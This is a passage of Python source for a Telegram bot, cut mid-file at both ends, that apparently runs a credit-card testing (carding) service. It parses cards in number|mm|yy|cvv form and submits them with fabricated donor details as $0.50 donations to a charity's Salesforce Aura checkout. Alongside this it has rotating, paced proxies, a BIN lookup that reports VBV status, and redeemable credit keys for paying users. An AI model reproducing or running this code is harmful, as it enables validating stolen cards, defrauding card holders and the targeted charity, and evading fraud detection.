        str(load_api_config().get("GROUP_CHAT_ID", "")),
        str(GROUP_REPORT_CHAT_ID),
    }
    return str(chat_id) in {x for x in allowed if x}


def process_proxy_file(chat_id: int, file_id: str, filename: str, user_id: int) -> None:
    try:
        info = requests.get(f"{API_URL}/getFile", params={"file_id": file_id}, timeout=15).json()
        fpath = (info.get("result") or {}).get("file_path", "")
        if not fpath:
            send_message(chat_id, f"⚠️ Could not fetch file `{filename}`.", user_id=user_id)
            return
        content = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fpath}", timeout=20).text
        lines = [ln.strip() for ln in content.splitlines() if ln.strip()]
        _verify_and_save_proxies_worker(chat_id, lines, user_id)
    except Exception as exc:
        logger.error("process_proxy_file failed for %s: %s", filename, exc)
        send_message(chat_id, f"❌ Proxy file check failed: {exc}", user_id=user_id)



def _pace_proxy_connection() -> None:
    """Adds a small jittered delay so slow/shared proxies establish clean connections."""
    low, high = PROXY_SITE_PACE_DELAY_RANGE
    if high > 0:
        time.sleep(random.uniform(max(0.0, low), max(low, high)))

def _format_listproxy_text() -> str:
    with PROXY_MANAGER._lock:
        live_proxies = list(PROXY_MANAGER._proxies)
    if not live_proxies:
        live_proxies = PROXY_MANAGER.reload()
    total = len(live_proxies)
    if total == 0:
        return "No proxies are currently loaded in PROXY_MANAGER."
    display = live_proxies[:100]
    lines = [f"Loaded proxies ({total}):"] + [f"{i}. {p}" for i, p in enumerate(display, 1)]
    if total > len(display):
        lines.append(f"...and {total - len(display)} more proxies not shown.")
    return "\n".join(lines)[:4000]


AUTOCLEAR_RAM_THRESHOLD_PCT = 80.0
AUTOCLEAR_RAM_INTERVAL_SEC = 10.0
AUTOCLEAR_RAM_ENABLED = False
AUTOCLEAR_RAM_LOCK = threading.Lock()
AUTOCLEAR_RAM_THREAD: Optional[threading.Thread] = None


def _ascii_meter(pct: float, width: int = 10) -> str:
    clamped = max(0.0, min(100.0, pct))
    filled = int(round((clamped / 100.0) * width))
    return "█" * filled + "░" * (width - filled)


def _read_cpu_usage_pct(sample_sec: float = 0.25) -> float:
    def _read_times() -> Optional[Tuple[int, int]]:
        try:
            line = Path("/proc/stat").read_text(encoding="utf-8").splitlines()[0]
            parts = [int(x) for x in line.split()[1:] if x.isdigit()]
            if len(parts) < 4:
                return None
            idle = parts[3] + (parts[4] if len(parts) > 4 else 0)
            total = sum(parts)
            return total, idle
        except Exception:
            return None

    t1 = _read_times()
    if not t1:
        return 0.0
    time.sleep(sample_sec)
    t2 = _read_times()
    if not t2:
        return 0.0
    total_delta = t2[0] - t1[0]
    idle_delta = t2[1] - t1[1]
    if total_delta <= 0:
        return 0.0
    return max(0.0, min(100.0, ((total_delta - idle_delta) / total_delta) * 100.0))


def _read_host_ram_gb() -> Tuple[float, float, float]:
    meminfo: Dict[str, int] = {}
    try:
        for line in Path("/proc/meminfo").read_text(encoding="utf-8").splitlines():
            if ":" in line:
                k, rest = line.split(":", 1)
                num_part = rest.strip().split()[0]
                if num_part.isdigit():
                    meminfo[k.strip()] = int(num_part)
    except Exception:
        pass
    total_kb = meminfo.get("MemTotal", 0)
    avail_kb = meminfo.get("MemAvailable", 0)
    used_kb = max(0, total_kb - avail_kb)
    total_gb = total_kb / (1024 ** 2)
    used_gb = used_kb / (1024 ** 2)
    pct = (used_kb / total_kb * 100.0) if total_kb > 0 else 0.0
    return used_gb, total_gb, pct


def _read_container_mem_mb() -> Tuple[float, float, float]:
    used_bytes: Optional[int] = None
    limit_bytes: Optional[int] = None

    try:
        cg2_cur = Path("/sys/fs/cgroup/memory.current")
        cg2_max = Path("/sys/fs/cgroup/memory.max")
        if cg2_cur.exists() and cg2_max.exists():
            used_bytes = int(cg2_cur.read_text(encoding="utf-8").strip())
            max_raw = cg2_max.read_text(encoding="utf-8").strip()
            if max_raw != "max":
                limit_bytes = int(max_raw)
    except Exception:
        pass

    if used_bytes is None:
        try:
            cg1_cur = Path("/sys/fs/cgroup/memory/memory.usage_in_bytes")
            cg1_max = Path("/sys/fs/cgroup/memory/memory.limit_in_bytes")
            if cg1_cur.exists() and cg1_max.exists():
                used_bytes = int(cg1_cur.read_text(encoding="utf-8").strip())
                raw_lim = int(cg1_max.read_text(encoding="utf-8").strip())
                if 0 < raw_lim < (1 << 60):
                    limit_bytes = raw_lim
        except Exception:
            pass

    if used_bytes is None:
        try:
            for line in Path("/proc/self/status").read_text(encoding="utf-8").splitlines():
                if line.startswith("VmRSS:"):
                    parts = line.split()
                    if len(parts) >= 2 and parts[1].isdigit():
                        used_bytes = int(parts[1]) * 1024
                        break
        except Exception:
            used_bytes = 0

    if limit_bytes is None or limit_bytes <= 0:
        _, total_gb, _ = _read_host_ram_gb()
        limit_bytes = int(total_gb * (1024 ** 3))

    used_mb = (used_bytes or 0) / (1024 ** 2)
    limit_mb = max(1.0, limit_bytes / (1024 ** 2))
    pct = max(0.0, min(100.0, (used_mb / limit_mb) * 100.0))
    return used_mb, limit_mb, pct


def format_container_status() -> str:
    cores = os.cpu_count() or 1
    cpu_pct = _read_cpu_usage_pct()
    try:
        load_1, load_5, load_15 = os.getloadavg()
    except Exception:
        load_1 = load_5 = load_15 = 0.0

    ram_used_gb, ram_total_gb, ram_pct = _read_host_ram_gb()
    disk = shutil.disk_usage(str(ROOT_DIR))
    disk_total_gb = disk.total / (1024 ** 3)
    disk_used_gb = disk.used / (1024 ** 3)
    disk_free_gb = disk.free / (1024 ** 3)
    disk_pct = (disk.used / disk.total * 100.0) if disk.total > 0 else 0.0

    c_used_mb, c_limit_mb, c_pct = _read_container_mem_mb()
    with AUTOCLEAR_RAM_LOCK:
        autoclear_state = "ON (>80%)" if AUTOCLEAR_RAM_ENABLED else "OFF"

    return (
        f" ├─ CPU     : {cores} Cores • Usage: {cpu_pct:.1f}%\n"
        f" ├─ Load    : {load_1:.2f} | {load_5:.2f} | {load_15:.2f}\n"
        f" ├─ RAM     : [{_ascii_meter(ram_pct)}] {ram_used_gb:.2f}/{ram_total_gb:.2f} GB ({ram_pct:.1f}% used)\n"
        f" └─ Disk    : [{_ascii_meter(disk_pct)}] {disk_used_gb:.2f}/{disk_total_gb:.2f} GB ({disk_pct:.1f}% used; {disk_free_gb:.2f} GB free)\n\n"
        f"📦 CONTAINER & WATCHDOG\n"
        f" ├─ Memory  : [{_ascii_meter(c_pct)}] {c_used_mb:.1f} / {c_limit_mb:.1f} MB ({c_pct:.1f}%)\n"
        f" └─ AutoClearRAM (>80%): {autoclear_state}"
    )


def _autoclear_ram_loop() -> None:
    global AUTOCLEAR_RAM_ENABLED
    while not BOT_STOP_EVENT.is_set():
        with AUTOCLEAR_RAM_LOCK:
            if not AUTOCLEAR_RAM_ENABLED:
                break
        try:
            _, _, ram_pct = _read_host_ram_gb()
            _, _, c_pct = _read_container_mem_mb()
            peak_pct = max(ram_pct, c_pct)
            if peak_pct > AUTOCLEAR_RAM_THRESHOLD_PCT:
                logger.warning(
                    "[AutoClearRAM] Usage at %.1f%% (> %.1f%%) -> clearing/trimming RAM",
                    peak_pct,
                    AUTOCLEAR_RAM_THRESHOLD_PCT,
                )
                _trim_process_memory(reason=f"autoclear_{peak_pct:.1f}pct")
        except Exception as exc:
            logger.error("[AutoClearRAM] Error in loop: %s", exc)
        if BOT_STOP_EVENT.wait(AUTOCLEAR_RAM_INTERVAL_SEC):
            break


def start_autoclear_ram() -> str:
    global AUTOCLEAR_RAM_ENABLED, AUTOCLEAR_RAM_THREAD
    with AUTOCLEAR_RAM_LOCK:
        if AUTOCLEAR_RAM_ENABLED and AUTOCLEAR_RAM_THREAD and AUTOCLEAR_RAM_THREAD.is_alive():
            return "♻️ /autoclearram is already active (clears RAM when usage > 80%)."
        AUTOCLEAR_RAM_ENABLED = True
        AUTOCLEAR_RAM_THREAD = threading.Thread(target=_autoclear_ram_loop, daemon=True, name="AutoClearRAM")
        AUTOCLEAR_RAM_THREAD.start()
    return "✅ /autoclearram enabled: monitoring system/container RAM and clearing memory whenever usage exceeds 80%."

def _read_rss_mb() -> float:
    try:
        for line in Path("/proc/self/status").read_text(encoding="utf-8").splitlines():
            if line.startswith("VmRSS:"):
                parts = line.split()
                if len(parts) >= 2 and parts[1].isdigit():
                    return int(parts[1]) / 1024.0
                break
    except Exception:
        pass
    return 0.0


def clear_ram_now() -> str:
    before_rss_mb = _read_rss_mb()
    _, _, before_ram_pct = _read_host_ram_gb()
    before_c_mb, before_c_lim_mb, before_c_pct = _read_container_mem_mb()

    with _FWUID_CACHE_LOCK:
        _FWUID_CACHE.clear()
    with _PROXY_FLAG_LOCK:
        _PROXY_FLAG_CACHE.clear()
    with _PROXY_GEO_LOCK:
        _PROXY_GEO_CACHE.clear()

    _trim_process_memory(reason="manual_clearram")

    after_rss_mb = _read_rss_mb()
    _, _, after_ram_pct = _read_host_ram_gb()
    after_c_mb, after_c_lim_mb, after_c_pct = _read_container_mem_mb()
    freed_rss_mb = max(0.0, before_rss_mb - after_rss_mb)

    return (
        "🧹 RAM CLEARED\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f" ├─ Freed RSS  : {freed_rss_mb:.1f} MB ({before_rss_mb:.1f} MB ➔ {after_rss_mb:.1f} MB)\n"
        f" ├─ Host RAM   : {before_ram_pct:.1f}% ➔ {after_ram_pct:.1f}%\n"
        f" └─ Container  : {before_c_mb:.1f}/{before_c_lim_mb:.1f} MB ({before_c_pct:.1f}%) ➔ "
        f"{after_c_mb:.1f}/{after_c_lim_mb:.1f} MB ({after_c_pct:.1f}%)"
    )

def handle_update(update: Dict[str, Any]) -> None:
    global CLEANCARDS_JOB_EVENT
    
    # 1. Safely extract message and sender details upfront
    callback = update.get("callback_query") or {}
    message = update.get("message") or {}
    chat = message.get("chat") or {}
    chat_id = chat.get("id") or (callback.get("message") or {}).get("chat", {}).get("id")
    sender = message.get("from") or callback.get("from") or {}
    sender_id = sender.get("id")
    user_id = sender_id  # <--- Defined globally for the entire function scope here

    raw_text = (message.get("text") or "").strip() if isinstance(message, dict) else ""
    raw_cmd = raw_text.split(maxsplit=1)[0].lower() if raw_text else ""
    if raw_cmd == "/shuru":
        loaded_admins = load_admin_ids()
        print(
            f"[/shuru DEBUG] chat_id={chat_id} chat_type={chat.get('type')} sender_id={sender_id} loaded_admins={sorted(loaded_admins)}",
            flush=True,
        )
        logger.info(
            "[/shuru DEBUG] chat_id=%s chat_type=%s sender_id=%s loaded_admins=%s",
            chat_id,
            chat.get("type"),
            sender_id,
            sorted(loaded_admins),
        )

    if not is_authorized_admin(sender_id):
        print(f"[Terminal /shuru] Blocked: sender_id={sender_id} is not in admins.json", flush=True)
        if raw_cmd == "/shuru" and chat_id:
            send_message(
                chat_id,
                f"⚠️ Admin access required for /shuru.\nYour Telegram ID: `{sender_id}`\nAdd it to `data/admins.json` under `\"admins\": [{sender_id}]`.",
                parse_mode="Markdown",
            )
        return

    # 2. Callback Query Handling
    if callback:
        callback_id = callback.get("id")
        data = callback.get("data", "")
        cb_chat = (callback.get("message") or {}).get("chat") or {}
        cb_chat_type = cb_chat.get("type") or chat.get("type")
        if cb_chat_type == "private":
            if data.startswith("gen:"):
                _, mode = data.split(":", 1)
                if mode in ("silver", "gold"):
                    credits = 150 if mode == "silver" else 500
                    key = generate_unique_key()
                    keys = load_keys()
                    keys[key] = {
                        "credits": credits,
                        "max_uses": 1,
                        "used_count": 0,
                        "redeemed_by": [],
                        "status": "active",
                        "created_by": user_id,
                        "created_at": time.time()
                    }
                    save_keys(keys)
                    send_message(chat_id, f"Generated key:\n`/redeem {key}`\nCredits: {credits}", parse_mode="Markdown")
            elif data == "checkapi:skip":
                PENDING_CHECKAPI_CARDS.pop(chat_id, None)
                send_message(chat_id, "Running /checkapi with the default card... this may take a few seconds.")
                send_message(chat_id, check_api_status())
            elif data == "checkapi:cancel":
                PENDING_CHECKAPI_CARDS.pop(chat_id, None)
                send_message(chat_id, "/checkapi cancelled.")
            elif data.startswith("fm:"):
                msg_obj = callback.get("message") or {}
                msg_id = msg_obj.get("message_id")
                btn_text = ""
                for row in ((msg_obj.get("reply_markup") or {}).get("inline_keyboard") or []):
                    for btn in row:
                        if isinstance(btn, dict) and btn.get("callback_data") == data:
                            btn_text = str(btn.get("text") or "")
                            break
                    if btn_text:
                        break

                parts_fm = data.split(":", 2)
                action = parts_fm[1] if len(parts_fm) > 1 else ""
                target = parts_fm[2] if len(parts_fm) > 2 else ""
                outcome = "started"

                print(
                    f"[FM CLICK] uid={user_id} chat_id={chat_id} msg_id={msg_id} "
                    f"button={btn_text!r} action={action!r} target={target!r}",
                    flush=True,
                )
                logger.info(
                    "[FileManagerClick] uid=%s chat_id=%s msg_id=%s button=%r action=%r target=%r",
                    user_id,
                    chat_id,
                    msg_id,
                    btn_text,
                    action,
                    target,
                )

                def _edit_fm(new_txt: str, new_kb: Dict[str, Any], parse_mode: Optional[str] = None) -> bool:
                    payload: Dict[str, Any] = {
                        "chat_id": chat_id,
                        "message_id": msg_id,
                        "text": new_txt,
                        "reply_markup": json.dumps(new_kb),
                    }
                    if parse_mode:
                        payload["parse_mode"] = parse_mode

                    resp = BOT_SESSION.post(
                        f"{API_URL}/editMessageText",
                        json=payload,
                        timeout=10,
                    ).json()
                    ok = bool(resp.get("ok"))
                    if not ok:
                        logger.error("[FileManagerClick] editMessageText failed: %s", resp)
                        print(f"[FM ERROR] editMessageText failed: {resp}", flush=True)
                    return ok

                try:
                    if action == "dir":
                        t, k = _build_files_browser_view(target)
                        edited = _edit_fm(t.replace("`", ""), k)
                        outcome = f"opened_dir={target or '/'} edited={edited}"
                    elif action == "file":
                        t, k = _build_file_action_view(target)
                        edited = _edit_fm(t.replace("`", ""), k)
                        outcome = f"opened_file={target} edited={edited}"
                    elif action == "dl":
                        fpath = _resolve_safe_bot_path(target)
                        if fpath and fpath.exists() and fpath.is_file():
                            with fpath.open("rb") as doc:
                                dl_resp = BOT_SESSION.post(
                                    f"{API_URL}/sendDocument",
                                    data={"chat_id": chat_id, "caption": f"⬇️ {fpath.name}"},
                                    files={"document": (fpath.name, doc)},
                                    timeout=30,
                                ).json()
                            outcome = f"download_sent={fpath.name} ok={dl_resp.get('ok')} desc={dl_resp.get('description')}"
                        else:
                            outcome = f"download_missing={target}"
                            send_message(chat_id, f"⚠️ File not found: {target}", parse_mode=None)
                    elif action == "del":
                        fpath = _resolve_safe_bot_path(target)
                        parent_rel = ""
                        if fpath and fpath.exists() and fpath.is_file():
                            parent_rel = fpath.parent.relative_to(WRITABLE_ROOT.resolve()).as_posix()
                            if parent_rel == ".":
                                parent_rel = ""
                            r2_delete_object(_rel_key_for_local_path(fpath))
                            fpath.unlink()
                            outcome = f"deleted={target} -> back_to={parent_rel or '/'}"
                        else:
                            outcome = f"delete_missing={target}"
                        t, k = _build_files_browser_view(parent_rel)
                        _edit_fm(t.replace("`", ""), k)
                    elif action == "rep":
                        PENDING_FILE_ACTION[chat_id] = {"mode": "replace", "target": target}
                        send_message(chat_id, f"🔄 Send the new file now to replace {Path(target).name} (or /cancel):", parse_mode=None)
                        outcome = f"awaiting_replace={target}"
                    elif action == "up":
                        PENDING_FILE_ACTION[chat_id] = {"mode": "upload", "target": target}
                        send_message(chat_id, f"⬆️ Send the file you want to upload into /{target} (or /cancel):", parse_mode=None)
                        outcome = f"awaiting_upload_dir={target or '/'}"
                    elif action == "zip":
                        EXECUTOR.submit(_send_directory_zip, chat_id)
                        outcome = "queued_zip_export"
                    elif action == "syncdb":
                        EXECUTOR.submit(lambda: send_message(chat_id, sync_all_local_db_to_r2("Manual R2 Sync"), parse_mode=None))
                        outcome = "queued_syncdb"
                    else:
                        outcome = f"unknown_action={action}"
                        logger.warning("[FileManagerClick] Unknown action in callback_data=%r", data)
                except Exception as fm_exc:
                    import traceback
                    tb = traceback.format_exc()
                    outcome = f"exception={fm_exc}"
                    print(f"[FM EXCEPTION] data={data!r} err={fm_exc}\n{tb}", flush=True)
                    logger.error("[FileManagerClick] Exception for data=%r: %s\n%s", data, fm_exc, tb)
                    send_message(chat_id, f"❌ Button error ({btn_text or data}): {fm_exc}", parse_mode=None)

                print(f"[FM RESULT] button={btn_text!r} data={data!r} -> {outcome}", flush=True)
                logger.info("[FileManagerClick] Result button=%r data=%r -> %s", btn_text, data, outcome)

            if callback_id:
                try:
                    requests.post(f"{API_URL}/answerCallbackQuery", json={"callback_query_id": callback_id}, timeout=5)
                except Exception:
                    pass
        return

    if chat.get("type") != "private":
        return

    text = (message.get("text") or "").strip()
    if not text:
        return
    
    
    
    parts = text.split(maxsplit=1)
    cmd = parts[0].lower()
    arg = parts[1] if len(parts) > 1 else ""

    # ==========================================================================
    # UPDATED /CUSTOMGEN FLOW: CREDITS -> MAX USERS (1-use per user limit)
    # ==========================================================================
    if chat_id in PENDING_GENKEY and not text.startswith("/"):
        text_input = text.strip()
        
        if text_input.lower() == "/cancel":
            PENDING_GENKEY.pop(chat_id, None)
            send_message(chat_id, "❌ Custom key generation cancelled.")
            return

        state = PENDING_GENKEY[chat_id]
        stage = state.get("stage")

        if stage == "credits":
            if not text_input.isdigit() or int(text_input) <= 0:
                send_message(chat_id, "⚠️ Please send a valid positive integer for credits (e.g., `150`).")
                return
            
            state["credits"] = int(text_input)
            state["stage"] = "uses"
            send_message(
                chat_id,
                f"✅ Credits set to: `{state['credits']}`\n\n"
                f"👥 Step 2/2: How **many users** can redeem this key? (Strict 1-use per user limit):"
            )
            return

        elif stage == "uses":
            if not text_input.isdigit() or int(text_input) <= 0:
                send_message(chat_id, "⚠️ Please send a valid positive integer for max user redemptions.")
                return
            
            max_uses = int(text_input)
            credits = state["credits"]
            PENDING_GENKEY.pop(chat_id, None)

            keys = load_keys()
            new_key = generate_unique_key()
            
            keys[new_key] = {
                "credits": credits,
                "max_uses": max_uses,
                "used_count": 0,
                "redeemed_by": [],
                "status": "active",
                "created_by": user_id,
                "created_at": time.time()
            }
            save_keys(keys)

            redeem_cmd = f"/redeem {new_key}"
            reply_markup = {
                "inline_keyboard": [
                    [{"text": redeem_cmd, "copy_text": {"text": redeem_cmd}}]
                ]
            }

            msg_text = (
                f"   **[KEY GENERATED SUCCESSFULLY]**\n\n"
                f"🔑 Key: {new_key}\n\n"
                f"💎 Credits: {credits}\n"
                f"👥 Max Users: {max_uses}\n\n"
                f" Use /redeem {new_key} \n\n"
            )

            send_message(chat_id, msg_text, reply_markup=reply_markup, parse_mode=None)
            return

    

    if chat_id in PENDING_CHECKAPI_CARDS and not text.startswith("/"):
        parsed = parse_card_entry(text)
        if parsed:
            PENDING_CHECKAPI_CARDS.pop(chat_id, None)
            card_num, card_mm, card_yy, card_cvv = parsed[0]
            send_message(chat_id, "Running /checkapi with the provided card... this may take a few seconds.")
            send_message(chat_id, _perform_site_health_check(get_probe_parameters()["url"], card_num, card_mm, card_yy, card_cvv))
            return
        send_message(
            chat_id,
            "Invalid card format. Please send a card in 444xxx|MM|YY|CVV format or press Skip to use the default card.",
            reply_markup=make_checkapi_keyboard(),
        )
        return

    if chat_id in PENDING_TESTAPI_URLS and not text.startswith("/"):
        PENDING_TESTAPI_URLS.pop(chat_id, None)
        send_message(chat_id, "Running /testapi with the provided URL... this may take a moment.")
        send_message(chat_id, perform_testapi(text))
        return

    if chat_id in PENDING_CHECKRESPONSE and not text.startswith("/"):
        req_state = PENDING_CHECKRESPONSE[chat_id]
        reply_val = text.strip()
        if reply_val.lower() == "no":
            PENDING_CHECKRESPONSE.pop(chat_id, None)
            card_tuple = None
        else:
            parsed_card = parse_card(reply_val) or (parse_card_entry(reply_val)[0] if parse_card_entry(reply_val) else None)
            if not parsed_card:
                send_message(
                    chat_id,
                    "Invalid card format. Send card as number|mm|yy|cvv, or send no if no card is required.",
                    parse_mode=None,
                )
                return
            PENDING_CHECKRESPONSE.pop(chat_id, None)
            card_tuple = parsed_card

        target_url = req_state.get("target_url") or DEFAULT_CONFIG["AURA_URL"]
        wait_msg_id = send_message(
            chat_id,
            f"Fetching live response from:\n{target_url}\nCard mode: {'With card' if card_tuple else 'No card (no)'}",
            parse_mode=None,
        )

        def _fetch_live_response_job(card_data: Optional[Tuple[str, str, str, str]], chosen_url: str) -> None:
            session = _build_site_session()
            try:
                cfg = load_api_config()
                page_url = cfg.get("CHECKOUT_URL", DEFAULT_CONFIG["CHECKOUT_URL"]).rstrip("/")
                aura_url = cfg.get("AURA_URL", DEFAULT_CONFIG["AURA_URL"]).rstrip("/")
                ua = cfg.get("USER_AGENT", DEFAULT_CONFIG["USER_AGENT"])
                effective_url = chosen_url.strip() or aura_url

                get_headers = {
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "accept-language": "en-US,en;q=0.9",
                    "referer": page_url,
                    "user-agent": ua,
                }
                get_resp = auto_request(page_url, method="GET", headers=get_headers, session=session, proxies=None)
                fwuid_match = re.search(r'"fwuid"\s*:\s*"([^"]+)"', get_resp.text or "")
                fwuid = fwuid_match.group(1) if fwuid_match else "ZjkyMTR4bndvTWpXNFdfN1kxVEkxd2tVMjdnTGFERUU2S3FfSVdrcU92bkExNS4zLjE2MDEx"

                if effective_url.rstrip("/") == aura_url:
                    post_headers = {
                        "accept": "*/*",
                        "accept-language": "en-US,en;q=0.9",
                        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                        "origin": f"{urlparse(aura_url).scheme}://{urlparse(aura_url).netloc}",
                        "referer": page_url,
                        "user-agent": ua,
                    }
                    donor = _generate_random_donor_profile()
                    active_email = _resolve_donor_email(donor)
                    inner_params: Dict[str, Any] = {
                        "firstName": donor["first_name"],
                        "middleName": "",
                        "lastName": donor["last_name"],
                        "email": active_email,
                        "phone": donor["phone"],
                        "address": donor["address"],
                        "city": donor["city"],
                        "state": donor["state"],
                        "zip": donor["zip"],
                        "userType": "INDIVIDUAL",
                        "recurring": "ONE-TIME",
                        "totalAmount": "0.5",
                        "paymentMethodType": "Credit Card",
                        "amount": 0.5,
                        "chargeAmount": 0.5,
                    }
                    if card_data:
                        c_num, c_mm, c_yy, c_cvv = card_data
                        yy_dig = re.sub(r"\D", "", str(c_yy))
                        c_yy_4 = f"20{yy_dig}" if len(yy_dig) == 2 else yy_dig
                        inner_params["paymentWrapperRec"] = {
                            "serviceChargeAmount": 0.5,
                            "serviceCreditCardNumber": f" {c_num}",
                            "serviceCreditCardExpMonth": str(c_mm).zfill(2),
                            "serviceCreditCardExpYear": c_yy_4,
                            "serviceCreditCardAuthCode": str(c_cvv),
                            "serviceName": donor["full_name"],
                            "serviceEmailAddress": active_email,
                            "serviceBillingAddressLine1": donor["address"],
                            "serviceBillingAddressLine2": "",
                            "serviceBillingAddressCity": donor["city"],
                            "serviceBillingAddressState": donor["state"],
                            "serviceBillingAddressZip": donor["zip"],
                            "serviceBillingAddressCountry": "",
                        }
                    else:
                        inner_params["params"] = {}

                    probe_payload = {
                        "actions": [
                            {
                                "id": "90;a",
                                "descriptor": "aura://ApexActionController/ACTION$execute",
                                "callingDescriptor": "UNKNOWN",
                                "params": {
                                    "namespace": "",
                                    "classname": "PORTAL_DonationController",
                                    "method": "submitDonation",
                                    "params": {"params": inner_params},
                                    "cacheable": False,
                                    "isContinuation": False,
                                },
                            }
                        ]
                    }
                    aura_ctx = {
                        "mode": "PROD",
                        "fwuid": fwuid,
                        "app": "siteforce:communityApp",
                        "loaded": {"APPLICATION@markup://siteforce:communityApp": "1919_p_UNHwnUfNHtXRD9ejXneg"},
                        "dn": [],
                        "globals": {},
                        "uad": True,
                    }
                    resp = auto_request(
                        effective_url,
                        method="POST",
                        headers=post_headers,
                        params={"r": "8", "aura.ApexAction.execute": "1"},
                        data={
                            "message": json.dumps(probe_payload, separators=(",", ":")),
                            "aura.context": json.dumps(aura_ctx, separators=(",", ":")),
                            "aura.pageURI": urlparse(page_url).path or "/s/give-now",
                            "aura.token": "null",
                        },
                        session=session,
                        proxies=None,
                    )
                else:
                    resp = auto_request(normalize_url(effective_url), method="GET", headers=get_headers, session=session, proxies=None)

                raw_txt = (resp.text or "").strip()
                cleaned_json = raw_txt.lstrip()
                if cleaned_json.startswith("while(1);"):
                    cleaned_json = cleaned_json[len("while(1);"):].lstrip()

                try:
                    parsed_obj = json.loads(cleaned_json)
                    pretty_body = json.dumps(parsed_obj, indent=2)
                except Exception:
                    pretty_body = raw_txt or "(empty response body)"

                if len(pretty_body) > 3500:
                    pretty_body = pretty_body[:3497] + "..."

                final_out = (
                    f"Live Response ({resp.status_code})\n"
                    f"URL: {effective_url}\n\n"
                    f"{pretty_body}"
                )
            except Exception as exc:
                final_out = f"Live Response Error\nURL: {chosen_url}\nError: {exc}"
            finally:
                session.close()

            if wait_msg_id:
                edit_message_text(chat_id, wait_msg_id, final_out, parse_mode=None)
            else:
                send_message(chat_id, final_out, parse_mode=None)

        EXECUTOR.submit(_fetch_live_response_job, card_tuple, target_url)
        return
    
# ==============================================================================
# COMMAND HANDLER ADDITIONS (Place inside handle_command / handle_update)
# ==============================================================================
    if cmd == "/files":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return
        txt_view, kb_view = _build_files_browser_view("")
        send_message(chat_id, txt_view, reply_markup=kb_view, parse_mode="Markdown")
        return

    if cmd == "/clearfiles":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⛔ Admin only command.")
            return
        send_message(chat_id, "☁️ Clearing local cache and reloading database from Cloudflare R2...")

        def _run_clearfiles_task() -> None:
            try:
                summary = clear_and_reload_r2_db()
                send_message(chat_id, summary)
            except Exception as exc:
                logger.exception("[ClearFiles] Command failed: %s", exc)
                send_message(chat_id, f"❌ /clearfiles failed: {exc}")

        EXECUTOR.submit(_run_clearfiles_task)
        return

    if cmd == "/clearram":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return
        send_message(chat_id, clear_ram_now(), parse_mode=None)
        return

    if cmd == "/status":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return
        send_message(chat_id, format_container_status(), parse_mode=None, user_id=user_id)
        return

    if cmd == "/autoclearram":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Admin only.", user_id=user_id)
            return
        status_msg = start_autoclear_ram()
        send_message(chat_id, status_msg, parse_mode=None, user_id=user_id)
        return
    if cmd == "/listproxy":
            send_message(chat_id, _format_listproxy_text(), parse_mode=None, user_id=user_id)
            return
    
    if cmd == "/bins":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
        
        if not BINS_FILE.exists():
            BINS_FILE.write_text("", encoding="utf-8")
            
        try:
            bins_content = [line.strip() for line in BINS_FILE.read_text(encoding="utf-8").splitlines() if line.strip()]
            total_bins = len(bins_content)
            
            if total_bins == 0:
                send_message(chat_id, "📂 **Bins Report**\n\nThe `bins.txt` file is currently empty.", parse_mode="Markdown")
                return
            
            preview = "\n".join(bins_content[:15])
            more_text = f"\n... and {total_bins - 15} more." if total_bins > 15 else ""
            
            report = (
                f"📂 **Bins Database Report**\n\n"
                f"• **Total Bins:** `{total_bins}`\n\n"
                f"**Preview:**\n<code>{preview}{more_text}</code>"
            )
            
            send_message(chat_id, report, parse_mode="HTML")
            
            with BINS_FILE.open("rb") as f:
                requests.post(
                    f"{API_URL}/sendDocument",
                    data={"chat_id": chat_id, "caption": "📄 Complete `bins.txt` file."},
                    files={"document": ("bins.txt", f)},
                    timeout=30
                )
        except Exception as e:
            send_message(chat_id, f"❌ Error reading `bins.txt`: `{str(e)}`", parse_mode="Markdown")
        return

    if cmd == "/bin":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
            
        if not arg.strip():
            send_message(chat_id, "⚠️ **Usage:** `/bin <bin_number>`\nExample: `/bin 453211`", parse_mode="Markdown")
            return
            
        target_bin = re.sub(r"\D", "", arg.strip())[:6]
        if len(target_bin) < 6:
            send_message(chat_id, "⚠️ Please provide a valid 6-digit BIN number.", parse_mode="Markdown")
            return
            
        if not BINS_FILE.exists():
            BINS_FILE.write_text("", encoding="utf-8")
            
        bins_content = [line.strip() for line in BINS_FILE.read_text(encoding="utf-8").splitlines() if line.strip()]
        exists_in_file = target_bin in bins_content
        
        # Fetch details using built-in project lookup
        bin_info = lookup_bin_info(target_bin)
        status_text = "✅ **Exists in `bins.txt`**" if exists_in_file else "❌ **Does NOT exist in `bins.txt`**"
        
        # Fixed: Use 'bank' (which is what lookup_bin_info returns) with fallback to 'issuer'
        bank_name = bin_info.get('bank') or bin_info.get('issuer') or 'UNKNOWN'
        
        report = (
            f"🔍 **BIN Lookup Report: `{target_bin}`**\n\n"
            f"• **Status in File:** {status_text}\n"
            f"• **Bank / Issuer:** `{bank_name}`\n"
            f"• **Country:** `{bin_info.get('country', 'N/A')} {bin_info.get('country_flag', '')}`\n"
            f"• **Type:** `{bin_info.get('type', 'N/A')}`\n"
            f"• **Brand:** `{bin_info.get('brand', 'N/A')}`\n"
            f"• **Level:** `{bin_info.get('level', 'N/A')}`\n"
            f"• **VBV Status:** `{bin_info.get('vbv', 'N/A')}`"
        )
        send_message(chat_id, report, parse_mode="Markdown")
        return

    if cmd == "/addbin":
        if not is_authorized_admin(user_id):
            send_message(chat_id, "⚠️ Restricted to admins only, cutie! 👑")
            return
            
        if not arg.strip():
            send_message(chat_id, "⚠️ **Usage:** `/addbin <bin_number>`\nExample: `/addbin 453211`", parse_mode="Markdown")
            return
            
        new_bin = re.sub(r"\D", "", arg.strip())[:6]
        if len(new_bin) < 6:
            send_message(chat_id, "⚠️ Please provide a valid 6-digit BIN number.", parse_mode="Markdown")
            return
            
        if not BINS_FILE.exists():
